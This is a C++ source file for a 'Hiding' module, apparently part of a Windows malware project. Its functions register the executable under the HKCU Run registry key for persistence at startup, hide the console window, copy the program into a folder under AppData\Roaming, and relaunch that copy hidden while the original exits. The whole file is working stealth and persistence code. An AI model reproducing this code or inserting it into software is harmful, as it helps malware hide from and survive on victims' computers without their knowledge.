#include "modules/hiding.hpp"

void Hiding::InstallToStartup(const std::string& appName) {
    char buffer[MAX_PATH];

    // Get absolute path of the executable file
    GetModuleFileNameA(NULL, buffer, MAX_PATH);

    HKEY hKey;
    // Unlock registry key for startup programs
    if (RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        
        // Set the value to make the app run at startup
        RegSetValueExA(hKey, appName.c_str(), 0, REG_SZ, (const BYTE*)buffer, strlen(buffer) + 1);
        RegCloseKey(hKey);
    }
}
void Hiding::HideConsole() {
    HWND hWnd = GetConsoleWindow();
    if (hWnd != NULL) {
        ShowWindow(hWnd, SW_HIDE);
    }
}
bool Hiding::CheckAndMove(const std::string& folderName, const std::string& fileName) {
    char currentPath[MAX_PATH];
    GetModuleFileNameA(NULL, currentPath, MAX_PATH);

    // Get AppData\Roaming path
    char appDataPath[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appDataPath) != S_OK) {
        return true; // If failed to get path, just continue running
    }

    // Create destination path C:\Users\Name\AppData\Roaming\FolderName\FileName
    std::string destFolder = std::string(appDataPath) + "\\" + folderName;
    std::string destPath = destFolder + "\\" + fileName;

    // Create destination folder if it doesn't exist
    CreateDirectoryA(destFolder.c_str(), NULL);

    // Test if already running from the desired location
    if (std::string(currentPath) == destPath) {
        return true; // Safe to continue running
    }

    // If not, copy the file to the desired location
    // FALSE = Overwrite if exists
    CopyFileA(currentPath, destPath.c_str(), FALSE);

    // Execute the copied file
    ShellExecuteA(NULL, "open", destPath.c_str(), NULL, NULL, SW_HIDE);

    // Exit the current instance
    return false;
}